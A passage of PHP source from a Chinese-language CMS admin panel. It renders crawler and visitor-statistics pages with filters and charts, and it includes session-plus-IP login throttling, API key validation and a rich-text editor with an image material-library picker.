    $h .= '<input type="hidden" name="dr" value="' . h($drs['dr']) . '"><input type="hidden" name="ds" value="' . h($drs['start']) . '"><input type="hidden" name="de" value="' . h($drs['end']) . '">';
    $h .= '<select name="eng" style="max-width:200px" onchange="this.form.submit()"><option value="">全部来源</option>';
    foreach ($engSet as $e) $h .= '<option value="' . h($e) . '"' . ($eng === $e ? ' selected' : '') . '>' . h($e) . '</option>';
    $h .= '</select><input type="text" name="kw" value="' . h($kw) . '" placeholder="IP / 访问地址 / 来源页面 关键词" style="max-width:280px">'
        . '<button class="btn btn-primary btn-sm" value="1">筛选</button>';
    if ($eng !== '' || $kw !== '' || $drs['dr'] !== 'all') $h .= '<a class="btn btn-line btn-sm" href="' . $base . '">重置</a>';
    $h .= '</form>';

    if (empty($rows)) {
        $h .= '<p class="muted" style="text-align:center;padding:26px">暂无记录' . ($isAi ? '（有 AI 爬虫访问后会自动出现）' : '') . '</p>';
    } else {
        // v2026.10.01：恢复 IP 列（此前因本站源站取不到真实 IP 而连同显示一起去掉，
        // 但 IP 是否可用取决于各客户服务器的部署方式，不该因单一环境删掉整列）
        $h .= '<table><thead><tr><th style="width:56px">序号</th><th>站点</th><th style="width:118px">IP</th><th>' . ($isAi ? 'AI 标识' : '搜索引擎') . '</th><th>来源页面</th><th>访问地址</th><th style="width:132px">访问时间</th></tr></thead><tbody>';
        $i = 0;
        foreach ($rows as $r) {
            $i++;
            $siteName = intval($r['site_id']) > 0 ? (isset($siteMap[intval($r['site_id'])]) ? $siteMap[intval($r['site_id'])] : ('#' . $r['site_id'])) : '—';
            $h .= '<tr><td>' . ($off + $i) . '</td>'
                . '<td>' . h($siteName) . '</td>'
                . '<td style="font-family:ui-monospace,Consolas,monospace;font-size:12px;color:#475569">' . h(trim((string)$r['ip']) !== '' ? $r['ip'] : '—') . '</td>'
                . '<td><span class="badge ' . ($isAi ? 't-faq' : 't-news') . '" title="UA: ' . h(mb_substr((string)$r['ua'], 0, 200)) . '">' . h($r['engine']) . '</span></td>'
                . '<td class="crawl-referer" title="' . h($r['referer']) . '">' . ($r['referer'] !== '' ? h(mb_substr($r['referer'], 0, 40)) : '—') . '</td>'
                . '<td class="crawl-url" title="' . h($r['url']) . '">' . h($r['url']) . '</td>'
                . '<td>' . h($r['created_at']) . '</td></tr>';
        }
        $h .= '</tbody></table>';
        if ($pages > 1) {
            $qs = '&eng=' . rawurlencode($eng) . '&kw=' . rawurlencode($kw) . $drs['qs'];
            $pv = max(1, $pg - 1); $nx = min($pages, $pg + 1);
            $h .= '<div style="display:flex;gap:8px;align-items:center;margin-top:12px;flex-wrap:wrap">'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=1' . $qs . '">首页</a>'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=' . $pv . $qs . '">上一页</a>'
                . '<span class="muted">第 ' . $pg . ' / ' . $pages . ' 页</span>'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=' . $nx . $qs . '">下一页</a>'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=' . $pages . $qs . '">末页</a></div>';
        }
    }
    $h .= '</div>';
    return $h;
}
// 真实访问统计（kind=human）：流量 / 访问次数 / 来源链接排名 / 访客设备
function dk_visit_render($pdo, $sites) {
    $siteMap = [];
    foreach ($sites as $s) $siteMap[intval($s['id'])] = $s['name'];
    $dev = trim((string)($_GET['dev'] ?? ''));
    $ref = trim((string)($_GET['ref'] ?? ''));
    $kw  = trim((string)($_GET['kw'] ?? ''));
    $pg  = max(1, intval($_GET['pg'] ?? 1));
    $per = 50;
    $base = 'admin.php?page=visits';
    // v2026.09.30：日期范围筛选（记录列表与下方来源/设备分布都跟随）
    $drs = dk_date_range($_GET['dr'] ?? '', $_GET['ds'] ?? '', $_GET['de'] ?? '');
    $dWhere = dk_date_where($drs); $dArgs = dk_date_args($drs);
    $distWhere = ($drs['dr'] !== 'all') ? $dWhere : ' AND created_at>=DATE_SUB(NOW(), INTERVAL 30 DAY)';
    $distArgs  = ($drs['dr'] !== 'all') ? $dArgs : [];
    $distLabel = ($drs['dr'] !== 'all') ? $drs['label'] : '近 30 天';
    // v2026.09.30 后续修正（重要）：原先用「该 IP 是否也出现在蜘蛛/AI 日志」做交叉判定来自动排除伪装成浏览器的抓取方，
    // 但本站部署在四层高防（傲盾）之后，源站只能看到高防节点 IP —— REMOTE_ADDR 对所有访问都是同一个 103.217.192.15，
    // 且没有任何 X-Forwarded-For / X-Real-IP 等转发头，真实访客 IP 根本取不到。
    // 结果：该判定把 100% 记录都排除了（统计恒为 0），且关联子查询会在大表上退化成全表扫描导致后台卡死。故彻底移除。
    // 真实流量质量改由 UA 规则在写入时把关（见 lib.php cms_log_crawler）；历史遗留垃圾可用「清理历史垃圾流量」清除。
    // 分布查询统一走 prepare（需要绑定日期参数）
    $distQ = function ($sql) use ($pdo, $distArgs) { $st = $pdo->prepare($sql); $st->execute($distArgs); return $st->fetchAll(); };

    $total = 0; $today = 0; $yesterday = 0; $week = 0; $month30 = 0; $refTop = []; $devDist = []; $osDist = []; $brDist = []; $devSet = []; $refSet = [];
    $refTopT = []; $devT = [];
    $filtered = 0; $pages = 1; $rows = []; $off = 0;
    try {
        $total = intval($pdo->query("SELECT COUNT(*) FROM crawler_logs WHERE kind='human'")->fetchColumn()) + cms_crawler_arch('human');
        $today = cms_crawler_range_total($pdo, 'human', date('Y-m-d'), date('Y-m-d'));
        $yesterday = cms_crawler_range_total($pdo, 'human', date('Y-m-d', strtotime('-1 day')), date('Y-m-d', strtotime('-1 day')));
        $week = cms_crawler_range_total($pdo, 'human', date('Y-m-d', strtotime('-6 day')), date('Y-m-d'));
        $month30 = cms_crawler_range_total($pdo, 'human', date('Y-m-d', strtotime('-29 day')), date('Y-m-d'));
        $refTop  = $distQ("SELECT ref_host, COUNT(*) c FROM crawler_logs WHERE kind='human'" . $distWhere . " GROUP BY ref_host ORDER BY c DESC LIMIT 12");
        $devDist = $distQ("SELECT device, COUNT(*) c FROM crawler_logs WHERE kind='human'" . $distWhere . " GROUP BY device ORDER BY c DESC");
        $osDist  = $distQ("SELECT os, COUNT(*) c FROM crawler_logs WHERE kind='human'" . $distWhere . " AND os<>'' GROUP BY os ORDER BY c DESC LIMIT 8");
        $brDist  = $distQ("SELECT browser, COUNT(*) c FROM crawler_logs WHERE kind='human'" . $distWhere . " AND browser<>'' GROUP BY browser ORDER BY c DESC LIMIT 8");
        // v2026.10.26：今日区块（当天来源排名 + 当天设备，独立于日期筛选）
        $refTopT = $pdo->query("SELECT ref_host, COUNT(*) c FROM crawler_logs WHERE kind='human' AND created_at>=CURDATE() AND ref_host<>'' GROUP BY ref_host ORDER BY c DESC LIMIT 12")->fetchAll();
        $devT = $pdo->query("SELECT device, COUNT(*) c FROM crawler_logs WHERE kind='human' AND created_at>=CURDATE() AND device<>'' GROUP BY device ORDER BY c DESC")->fetchAll();
        foreach ($pdo->query("SELECT DISTINCT device FROM crawler_logs WHERE kind='human' AND device<>'' ORDER BY device")->fetchAll() as $r) $devSet[] = $r['device'];
        foreach ($pdo->query("SELECT DISTINCT ref_host FROM crawler_logs WHERE kind='human' AND ref_host<>'' ORDER BY ref_host LIMIT 60")->fetchAll() as $r) $refSet[] = $r['ref_host'];
    } catch (Exception $e) {}

    // v2026.11.11：明细只保留近 N 天；更早记录只汇总显示总数
    $where = "kind='human' AND created_at>=DATE_SUB(NOW(), INTERVAL " . intval(cms_setting('crawler_keep_days','7')) . " DAY)" . $dWhere; $args = $dArgs;
    if ($dev !== '') { $where .= " AND device=?"; $args[] = $dev; }
    if ($ref !== '') { $where .= " AND ref_host=?"; $args[] = $ref; }
    if ($kw !== '') { $where .= " AND (ip LIKE ? OR url LIKE ? OR referer LIKE ? OR ua LIKE ?)"; $lk = '%' . $kw . '%'; array_push($args, $lk, $lk, $lk, $lk); }
    try {
        $st = $pdo->prepare("SELECT COUNT(*) FROM crawler_logs WHERE $where"); $st->execute($args); $filtered = intval($st->fetchColumn());
        $pages = max(1, (int)ceil($filtered / $per));
        if ($pg > $pages) $pg = $pages;
        $off = ($pg - 1) * $per;
        $st = $pdo->prepare("SELECT * FROM crawler_logs WHERE $where ORDER BY id DESC LIMIT $per OFFSET $off"); $st->execute($args);
        $rows = $st->fetchAll();
    } catch (Exception $e) {}

    $h = '';
    // v2026.11.17：时间范围工具条前置到统计卡上方
    $h .= '<form method="get" class="matg-form" style="margin-bottom:12px"><input type="hidden" name="page" value="visits">';
    $h .= dk_date_bar($base, $drs, '&dev=' . rawurlencode($dev) . '&ref=' . rawurlencode($ref) . '&kw=' . rawurlencode($kw));
    $h .= '</form>';
    if (isset($_GET['cleaned'])) $h .= '<div class="alert-ok" style="background:#eff6ff;border-color:#bfdbfe;color:#1d4ed8">已清理 ' . intval($_GET['cleaned']) . ' 条历史采集/蜘蛛垃圾记录。</div>';
    $h .= '<div class="alert-ok" style="background:#ecfdf5;border-color:#d1fae5;color:#047857">网站真实访问统计：记录每一位访客的访问（页面、来源、设备、系统、浏览器、IP），用于分析流量与来源效果。'
        . '<br><span style="font-size:12px;opacity:.85">说明：IP 能否取到真实值取决于你服务器的部署方式——站点若在 CDN / 高防 / 反向代理之后且未透传真实 IP，源站记录到的会是代理节点 IP（多行显示同一个 IP 即属此情况），这是环境限制，不是统计出错。</span>'
        . '<br><span style="font-size:12px;opacity:.85">访客按 1/' . intval(cms_setting('crawler_sample_rate','10')) . ' 抽样记录；明细仅保留近 ' . intval(cms_setting('crawler_keep_days','7')) . ' 天，更早记录已汇总进「累计」次数，不再逐条展示。</span>'
        . '<br><span style="font-size:12px;opacity:.85">日期筛选：选择「起止日期」后点右侧「查询」；或直接点上方的「今日 / 昨日 / 近 7 天 / 近 30 天」快捷范围。设备、来源与关键词筛选会保留当前日期范围。</span></div>';
    // v1.11：图标 KPI 卡（点击切换时间范围；近 7 天卡带迷你趋势线）
    $series7 = dk_series7($pdo, 'human');
    $kcards = [
        ['', $total, '累计访问', '🧭'],
        ['today', $today, '今日访问', '📈'],
        ['yesterday', $yesterday, '昨日访问', '🕘'],
        ['7d', $week, '近 7 天', '📅'],
        ['30d', $month30, '近 30 天', '🗓'],
    ];
    $h .= '<div class="kpi-grid">';
    foreach ($kcards as $i => $cd) {
        $on = (($cd[0] === '' && in_array($drs['dr'], ['all', 'custom'], true)) || $drs['dr'] === $cd[0]);
        $href = $base . ($cd[0] === '' ? '' : '&dr=' . $cd[0]) . '&dev=' . rawurlencode($dev) . '&ref=' . rawurlencode($ref) . '&kw=' . rawurlencode($kw);
        $h .= dk_kpi_card($cd[3], $i, $cd[1], $cd[2], $href, $on,
            $cd[0] === 'today' ? dk_trend_badge($today, $yesterday) : '',
            $cd[0] === '7d' ? dk_svg_spark($series7) : '');
    }
    $h .= '</div>';

    // 图表区：趋势面积图 + 设备占比环形图
    $refTotal = 0; foreach ($refTop as $__r) $refTotal += intval($__r['c']);
    $h .= '<div class="chart-grid">';
    $h .= dk_trend_html($pdo, 'human', '近 7 天访问趋势');
    $h .= dk_donut_card('访客设备占比', $devDist, 'device', '次', $base, 'dev');
    $h .= '</div>';

    // 图表区：来源排行（横向条形）+ 24 小时时段热力
    $h .= '<div class="chart-grid">';
    $h .= '<div class="chart-card"><div class="chart-head"><h3>来源链接排名</h3><span>' . h($distLabel) . ' · ' . count($refTop) . ' 个来源</span></div>'
        . dk_hbar_list($refTop, 'ref_host', 'engine', $refTotal, $base, 'ref') . '</div>';
    $h .= dk_hours_card($pdo, 'human', '访问时段分布');
    $h .= '</div>';

    // 今日区块：来源排行 + 设备环形图
    if ($today > 0) {
        $baseT = $base . '&dr=today';
        $h .= '<div class="chart-grid">';
        $h .= '<div class="chart-card"><div class="chart-head"><h3>今日来源排名</h3><span>当天 · 点击可筛选</span></div>'
            . dk_hbar_list($refTopT, 'ref_host', 'engine', $today, $baseT, 'ref') . '</div>';
        $h .= dk_donut_card('今日访客设备', $devT, 'device', '次', $baseT, 'dev');
        $h .= '</div>';
    }

    // 系统 / 浏览器：双列横向排行
    $h .= '<div class="chart-grid">';
    $h .= '<div class="chart-card"><div class="chart-head"><h3>操作系统</h3><span>' . h($distLabel) . '</span></div>'
        . dk_hbar_list($osDist, 'os', 'os', 0, $base) . '</div>';
    $h .= '<div class="chart-card"><div class="chart-head"><h3>浏览器</h3><span>' . h($distLabel) . '</span></div>'
        . dk_hbar_list($brDist, 'browser', 'browser', 0, $base) . '</div>';
    $h .= '</div>';

    $h .= '<div class="card"><div class="toolbar"><h3 style="margin:0">真实访问记录 <span class="muted" style="font-weight:500">（共 ' . $filtered . ' 条）</span></h3>'
        . '<span style="display:inline-flex;gap:8px;align-items:center">'
        . '<a class="btn btn-primary btn-sm" href="' . $base . '&cleanup_bots=1&csrf=' . csrf_token() . '" onclick="return confirm(\'将按 UA 规则识别并清除历史遗留的采集/蜘蛛垃圾记录（如 DataForSeoBot、Amzn-SearchBot 等），真实访客保留。确认继续？\')">清理历史垃圾流量</a>'
        . '<a class="btn btn-line btn-sm" href="' . $base . '&clear_crawlers=human&csrf=' . csrf_token() . '" onclick="return confirm(\'确认清空全部真实访问记录？不可恢复\')">清空记录</a>'
        . '</span></div>';
    $h .= '<form method="get" class="matg-form" style="margin-bottom:12px"><input type="hidden" name="page" value="visits">';
    // v2026.11.17：时间范围已前置，此处用隐藏字段保留，避免筛选时丢失时间范围
    $h .= '<input type="hidden" name="dr" value="' . h($drs['dr']) . '"><input type="hidden" name="ds" value="' . h($drs['start']) . '"><input type="hidden" name="de" value="' . h($drs['end']) . '">';
    $h .= '<select name="dev" style="max-width:140px"><option value="">全部设备</option>';
    foreach ($devSet as $d) $h .= '<option value="' . h($d) . '"' . ($dev === $d ? ' selected' : '') . '>' . h($d) . '</option>';
    $h .= '</select><select name="ref" style="max-width:180px"><option value="">全部来源</option>';
    foreach ($refSet as $rr) $h .= '<option value="' . h($rr) . '"' . ($ref === $rr ? ' selected' : '') . '>' . h($rr) . '</option>';
    $h .= '</select><input type="text" name="kw" value="' . h($kw) . '" placeholder="IP / 访问地址 / referer / UA" style="max-width:240px">'
        . '<button class="btn btn-primary btn-sm" value="1">筛选</button>';
    if ($dev !== '' || $ref !== '' || $kw !== '' || $drs['dr'] !== 'all') $h .= '<a class="btn btn-line btn-sm" href="' . $base . '">重置</a>';
    $h .= '</form>';

    if (empty($rows)) {
        $h .= '<p class="muted" style="text-align:center;padding:26px">暂无访问记录（有真实访客访问后会自动出现）</p>';
    } else {
        $h .= '<table><thead><tr><th style="width:56px">序号</th><th>站点</th><th style="width:118px">IP</th><th>设备</th><th>系统</th><th>浏览器</th><th>来源</th><th>访问地址</th><th style="width:132px">访问时间</th></tr></thead><tbody>';
        $i = 0;
        foreach ($rows as $r) {
            $i++;
            $siteName = intval($r['site_id']) > 0 ? (isset($siteMap[intval($r['site_id'])]) ? $siteMap[intval($r['site_id'])] : ('#' . $r['site_id'])) : '—';
            $h .= '<tr><td>' . ($off + $i) . '</td>'
                . '<td>' . h($siteName) . '</td>'
                . '<td style="font-family:ui-monospace,Consolas,monospace;font-size:12px;color:#475569">' . h(trim((string)$r['ip']) !== '' ? $r['ip'] : '—') . '</td>'
                . '<td>' . h($r['device'] !== '' ? $r['device'] : '—') . '</td>'
                . '<td>' . h($r['os'] !== '' ? $r['os'] : '—') . '</td>'
                . '<td title="UA: ' . h(mb_substr((string)$r['ua'], 0, 200)) . '">' . h($r['browser'] !== '' ? $r['browser'] : '—') . '</td>'
                . '<td>' . h($r['ref_host'] !== '' ? $r['ref_host'] : '—') . '</td>'
                . '<td class="crawl-url" title="' . h($r['url']) . '">' . h($r['url']) . '</td>'
                . '<td>' . h($r['created_at']) . '</td></tr>';
        }
        $h .= '</tbody></table>';
        if ($pages > 1) {
            $qs = '&dev=' . rawurlencode($dev) . '&ref=' . rawurlencode($ref) . '&kw=' . rawurlencode($kw) . $drs['qs'];
            $pv = max(1, $pg - 1); $nx = min($pages, $pg + 1);
            $h .= '<div style="display:flex;gap:8px;align-items:center;margin-top:12px;flex-wrap:wrap">'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=1' . $qs . '">首页</a>'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=' . $pv . $qs . '">上一页</a>'
                . '<span class="muted">第 ' . $pg . ' / ' . $pages . ' 页</span>'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=' . $nx . $qs . '">下一页</a>'
                . '<a class="btn btn-line btn-sm" href="' . $base . '&pg=' . $pages . $qs . '">末页</a></div>';
        }
    }
    $h .= '</div>';
    return $h;
}
// 分布小卡（设备 / 系统 / 浏览器）
function dk_dist_block($title, $rows, $col, $filterKey, $base) {
    $sum = 0; foreach ($rows as $r) $sum += intval($r['c']);
    $h = '<div class="dist-block"><div class="dist-t">' . h($title) . '</div>';
    if (empty($rows)) return $h . '<div class="muted">暂无数据</div></div>';
    $type = ($filterKey === 'dev') ? 'device' : ($col === 'os' ? 'os' : 'browser');
    $i = 0;
    foreach ($rows as $r) {
        $v = (string)$r[$col];
        $c = intval($r['c']);
        $pct = $sum > 0 ? round($c / $sum * 100) : 0;
        $label = $v !== '' ? $v : '未知';
        $name = ($filterKey === 'dev') ? ('<a href="' . $base . '&dev=' . rawurlencode($v) . '">' . h($label) . '</a>') : h($label);
        list($bg, $fg) = dk_an_tone($i);
        $h .= '<div class="dist-row">'
            . '<span class="d-ic" style="background:' . $bg . ';color:' . $fg . '">' . dk_an_icon($type, $label) . '</span>'
            . '<span class="d-nm">' . $name . '</span>'
            . '<span class="d-bar"><i style="width:' . $pct . '%;background:' . $fg . '"></i></span>'
            . '<b>' . $pct . '%</b></div>';
        $i++;
    }
    return $h . '</div>';
}
// 登录频控（v2026.12.14 迁移后修复）：
// 高防线路下所有访客的 REMOTE_ADDR 都是同一个节点 IP，纯 IP 计数会互相锁死；
// 这里改为「会话 + IP」维度，并把「密钥登录」和「账号密码登录」分开计数，
// 避免插件用旧密钥反复失败把管理员的密码登录锁住。
function dk_login_key($suffix, $scope = 'pw') {
    $ip = cms_client_ip();
    $sid = (string)session_id();
    return 'login_' . $scope . '_' . $suffix . '_' . md5($ip . '|' . $sid);
}
function dk_login_locked($scope = 'pw') {
    return intval(cms_setting(dk_login_key('lock', $scope), '0')) > time();
}
function dk_login_fail($scope = 'pw', $limit = 10) {
    $fk = dk_login_key('fail', $scope);
    $n = intval(cms_setting($fk, '0')) + 1;
    cms_setting_save($fk, (string)$n);
    if ($n >= $limit) {
        cms_setting_save(dk_login_key('lock', $scope), (string)(time() + 900));
        cms_setting_save($fk, '0');
    }
}
function dk_login_reset($scope = 'pw') {
    cms_setting_save(dk_login_key('fail', $scope), '0');
    cms_setting_save(dk_login_key('lock', $scope), '0');
}
function admin_key_ok($k) {
    $k = trim((string)$k);
    if ($k === '') return false;
    // v5.28.77 安全加固：dev key 为空时**必须直接拒绝**——否则源码默认的空值会变成一条"任何人都能用"的合法凭证（可直接登录后台、直调全部API）
    if (defined('CMS_DEV_API_KEY') && CMS_DEV_API_KEY !== '' && $k === CMS_DEV_API_KEY) return true;
    // 注：已移除「后台明文口令 CMS_ADMIN_PASS 也能当 key 登录」的通道，避免口令与密钥混用被爆破
    try {
        $st = cms_db()->prepare('SELECT key_value, expires_at FROM api_keys WHERE key_value=? AND status=1 LIMIT 1');
        $st->execute([$k]);
        $row = $st->fetch();
        if ($row && (empty($row['expires_at']) || strtotime($row['expires_at']) >= time())) return true;
    } catch (Exception $e) {}
    return false;
}
// 存储占用统计（dashboard 用）：目录体积递归统计 + 容量格式化
function cms_dir_size($dir) {
    $size = 0;
    try {
        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir, FilesystemIterator::SKIP_DOTS));
        foreach ($it as $f) { if ($f->isFile()) $size += $f->getSize(); }
    } catch (Exception $e) {}
    return $size;
}
function cms_fmt_b($b) {
    $b = max(0, (float)$b);
    if ($b >= 1073741824) return round($b / 1073741824, 2) . ' GB';
    if ($b >= 1048576) return round($b / 1048576, 2) . ' MB';
    if ($b >= 1024) return round($b / 1024, 1) . ' KB';
    return $b . ' B';
}
// 富文本编辑器字段（文章 / 产品 / 问答 / 单页 共用同一套工具栏与清空逻辑）
function dk_editor_field($edit, $label = '正文') {
    ?>
    <div class="field">
      <label class="f"><?php echo h($label); ?></label>
      <input type="file" id="dkImgFile" accept="image/*" multiple style="display:none" onchange="dkImgDo(this)">
      <div id="dkWangToolbar" class="dk-wang-toolbar"></div>
      <div id="dkEditor" class="dk-wang-editor" style="height:460px;border:1px solid #e5e9f2;border-top:0;border-radius:0 0 8px 8px"></div>
      <textarea name="content" id="dkContent" style="display:none"><?php echo h($edit['content'] ?? ''); ?></textarea>
      <p class="editor-tip">编辑器由 wangEditor 提供；工具栏「🗂 素材库 / ⬆ 上传图片」直接调用 CMS 素材库。</p>
    </div>
    <?php
}
// 编辑器脚本（每个编辑页仅输出一次）：含本地图片上传 + 素材库选图插入
function dk_editor_script() {
    $pdo = cms_db();
    try { $dkMats = $pdo->query('SELECT id,name,url,group_id FROM materials ORDER BY id DESC LIMIT 500')->fetchAll(); }
    catch (Exception $e) { $dkMats = []; }
    try { $dkGrps = $pdo->query('SELECT id,name FROM material_groups ORDER BY sort_order, id')->fetchAll(); }
    catch (Exception $e) { $dkGrps = []; }
    // 用 HEX 标记转义，避免素材名/URL 里的 </script> 等破坏内联脚本
    $dkFlags = JSON_UNESCAPED_UNICODE | JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT;
    $dkMatsJs = json_encode(array_map(function ($m) {
        return ['i' => intval($m['id']), 'n' => (string)$m['name'], 'u' => (string)$m['url'], 'g' => intval($m['group_id'])];
    }, $dkMats), $dkFlags);
    $dkGrpsJs = json_encode(array_map(function ($g) {
        return ['id' => intval($g['id']), 'n' => (string)$g['name']];
    }, $dkGrps), $dkFlags);
    ?>
    <script>
    var DK_MATS = <?php echo $dkMatsJs ?: '[]'; ?>;
    var DK_MAT_GROUPS = <?php echo $dkGrpsJs ?: '[]'; ?>;
    (function(){
      var ed=document.getElementById('dkEditor'), src=document.getElementById('dkContent');
      if(!ed) return;
      var wang=null; // wangEditor 实例，初始化后置位；null 表示降级到原生 contenteditable
      window.dkEsc=function(s){ return String(s==null?'':s).replace(/&/g,'&amp;').replace(/"/g,'&quot;').replace(/</g,'&lt;').replace(/>/g,'&gt;'); };
      // 点击工具栏按钮会让编辑器失焦，先记住光标位置，插入图片前还原（仅原生降级模式用到）
      var savedRange=null;
      function saveSel(){ try{ var s=window.getSelection(); if(s&&s.rangeCount&&ed.contains(s.anchorNode)) savedRange=s.getRangeAt(0).cloneRange(); }catch(e){} }
      ed.addEventListener('keyup',saveSel); ed.addEventListener('mouseup',saveSel); ed.addEventListener('blur',saveSel);
      // 图片/素材插入：优先走 wangEditor，失败则降级到原生 execCommand
      function insertHtml(html){
        if(wang){ try{ wang.focus(); wang.dangerouslyInsertHtml(html); return; }catch(e){} }
        ed.focus();
        try{ var s=window.getSelection(); if(savedRange){ s.removeAllRanges(); s.addRange(savedRange); } }catch(e){}
        var ok=false;
        try{ ok=document.execCommand('insertHTML',false,html); }catch(e){ ok=false; }
        if(!ok) ed.innerHTML += html;
        saveSel();
      }
      window.dkInsertHtml=function(h){ insertHtml(h); };
      window.dkCmd=function(c,v){ ed.focus(); try{ document.execCommand(c,false,v||null); }catch(e){} };
      window.dkLink=function(){ var u=prompt('链接地址','https://'); if(u) insertHtml('<a href="'+dkEsc(u)+'" target="_blank" rel="noopener">'+dkEsc(u)+'</a>'); };
      window.dkImage=function(){ var u=prompt('图片地址','https://'); if(u) insertHtml('<p><img src="'+dkEsc(u)+'" style="max-width:100%;height:auto"></p>'); };
      // ---- 上传本地图片（AJAX，落到 /uploads/ 并同时登记进素材库）----
      window.dkImgUpload=function(){ var f=document.getElementById('dkImgFile'); if(f) f.click(); };
      window.dkImgDo=function(inp){
        var fs=inp.files; if(!fs||!fs.length) return;
        var fd=new FormData(); fd.append('dk_action','upload_image');
        for(var i=0;i<fs.length;i++) fd.append('files[]',fs[i]);
        var xhr=new XMLHttpRequest();
        xhr.open('POST','admin.php',true);
        xhr.onload=function(){
          inp.value='';
          var r=null; try{ r=JSON.parse(xhr.responseText); }catch(e){}
          if(!r||!r.ok){ alert('上传失败：'+((r&&r.msg)||'服务器返回异常')); return; }
          (r.urls||[]).forEach(function(u){ insertHtml('<p><img src="'+dkEsc(u)+'" style="max-width:100%;height:auto"></p>'); });
        };
        xhr.onerror=function(){ inp.value=''; alert('上传失败：网络错误'); };
        xhr.send(fd);
      };
      // ---- 素材库弹窗：分组筛选 + 每页 25 张分页 + 点图插入 ----
      // 弹窗样式随 JS 一起注入：与生成标记的脚本版本绑定，
      // 这样即便浏览器缓存了旧 admin.css，弹窗布局也不会错乱。
      var DK_MAT_PAGE=25;
      var DK_MAT_CSS=[
        '.dk-mat-modal{display:none;position:fixed;inset:0;z-index:9999}',
        '.dk-mat-modal.on{display:block}',
        '.dk-mat-mask{position:absolute;inset:0;background:rgba(15,23,42,.45)}',
        '.dk-mat-panel{position:relative;width:min(1000px,94vw);max-height:80vh;margin:4vh auto 0;background:#fff;border-radius:14px;box-shadow:0 20px 50px rgba(15,23,42,.3);display:flex;flex-direction:column;overflow:hidden}',
        // 头部 / 分类栏 / 底部：flex:0 0 auto 保证不被压缩（否则图片多、网格需要空间时分类栏会被挤没）
        '.dk-mat-head{flex:0 0 auto;display:flex;align-items:center;gap:8px;padding:12px 14px;border-bottom:1px solid #e5e9f2;font-size:14.5px;background:#fff;flex-wrap:nowrap}',
        '.dk-mat-head b{white-space:nowrap}',
        '.dk-mat-hint{color:#94a3b8;font-size:12.5px;font-weight:500;white-space:nowrap;overflow:hidden;text-overflow:ellipsis;flex:0 1 auto;min-width:0}',
        '.dk-mat-x{border:0;background:#f1f5f9;border-radius:8px;width:28px;height:28px;cursor:pointer;font-size:14px;color:#475569;flex:0 0 auto}',
        '.dk-mat-x:hover{background:#e2e8f0}',
        '.dk-mat-search{margin-left:auto;flex:0 1 170px;min-width:96px;width:170px;padding:6px 9px;border:1px solid #e5e9f2;border-radius:8px;font-size:12.5px;font-family:inherit}',
        '.dk-mat-search:focus{outline:none;border-color:#c9dcfa;box-shadow:0 0 0 3px rgba(29,78,216,.1)}',
        '.dk-mat-go{border:1px solid #c9dcfa;background:#eef3fd;border-radius:8px;padding:5px 12px;font-size:12.5px;font-weight:600;color:#1d4ed8;cursor:pointer;white-space:nowrap;flex:0 0 auto}',
        '.dk-mat-go:hover{background:#eef3fd}',
        '.dk-mat-up{border:1px solid #e5e9f2;background:#fff;border-radius:8px;padding:5px 10px;font-size:12.5px;font-weight:600;color:#334155;cursor:pointer;white-space:nowrap;flex:0 0 auto}',
        '.dk-mat-up:hover{border-color:#c9dcfa;background:#f8fafc;color:#1d4ed8}',
        '@media(max-width:900px){.dk-mat-hint{display:none}.dk-mat-search{flex:1 1 auto}}',
        '.dk-mat-chips{flex:0 0 auto;display:flex;flex-wrap:wrap;align-content:flex-start;gap:6px;padding:9px 16px;border-bottom:1px solid #e5e9f2;max-height:104px;overflow:auto;background:#fff}',
        '.dk-mat-chip{border:1px solid #e5e9f2;background:#fff;border-radius:999px;padding:3px 11px;font-size:12px;font-weight:600;color:#334155;cursor:pointer;max-width:220px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}',
        '.dk-mat-chip:hover{border-color:#c9dcfa;background:#f8fafc}',
        '.dk-mat-chip.on{border-color:#1d4ed8;background:#eef3fd;color:#1d4ed8}',
        // 图片区：唯一可伸缩/可滚动的区域
        '.dk-mat-grid{flex:1 1 auto;display:grid;grid-template-columns:repeat(5,1fr);gap:12px;padding:14px 16px;overflow:auto;min-height:0}',
        '.dk-mat-card{border:1px solid #e5e9f2;border-radius:10px;overflow:hidden;background:#fff;cursor:pointer;display:flex;flex-direction:column;position:relative}',
        '.dk-mat-acts{position:absolute;top:6px;right:6px;display:flex;gap:4px;z-index:2}',
        '.dk-mat-act{border:0;background:rgba(15,23,42,.68);color:#fff;border-radius:7px;width:26px;height:26px;cursor:pointer;font-size:12px;line-height:1;display:flex;align-items:center;justify-content:center}',
        '.dk-mat-act:hover{background:#1d4ed8}',
        '.dk-mat-act.del:hover{background:#ef4444}',
        '.dk-mat-card:hover{border-color:#1d4ed8;box-shadow:0 0 0 2px rgba(29,78,216,.15)}',
        '.dk-mat-ph{display:flex;align-items:center;justify-content:center;aspect-ratio:1/1;background:#f1f5f9;overflow:hidden}',
        // contain + max 约束：图片等比缩放到完整可见，且小图不被放大
        '.dk-mat-ph img{max-width:100%;max-height:100%;width:auto;height:auto;object-fit:contain;display:block}',
        '.dk-mat-nm{padding:7px 9px;font-size:12px;font-weight:600;color:#334155;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}',
        '.dk-mat-foot{flex:0 0 auto;display:flex;align-items:center;gap:10px;padding:10px 16px;border-top:1px solid #e5e9f2;background:#f8fafc;flex-wrap:wrap}',
        '.dk-mat-info{color:#64748b;font-size:12.5px}',
        '.dk-mat-pager{margin-left:auto;display:flex;gap:4px;flex-wrap:wrap;align-items:center}',
        '.dk-mat-pager button{border:1px solid #e5e9f2;background:#fff;border-radius:7px;min-width:30px;padding:4px 8px;font-size:12.5px;font-weight:600;color:#334155;cursor:pointer}',
        '.dk-mat-pager button:hover:not(:disabled){border-color:#c9dcfa;background:#eef3fd;color:#1d4ed8}',
        '.dk-mat-pager button.on{border-color:#1d4ed8;background:#1d4ed8;color:#fff}',
        '.dk-mat-pager button:disabled{opacity:.45;cursor:default}',
        '.dk-mat-pager span{color:#94a3b8;padding:0 2px}',
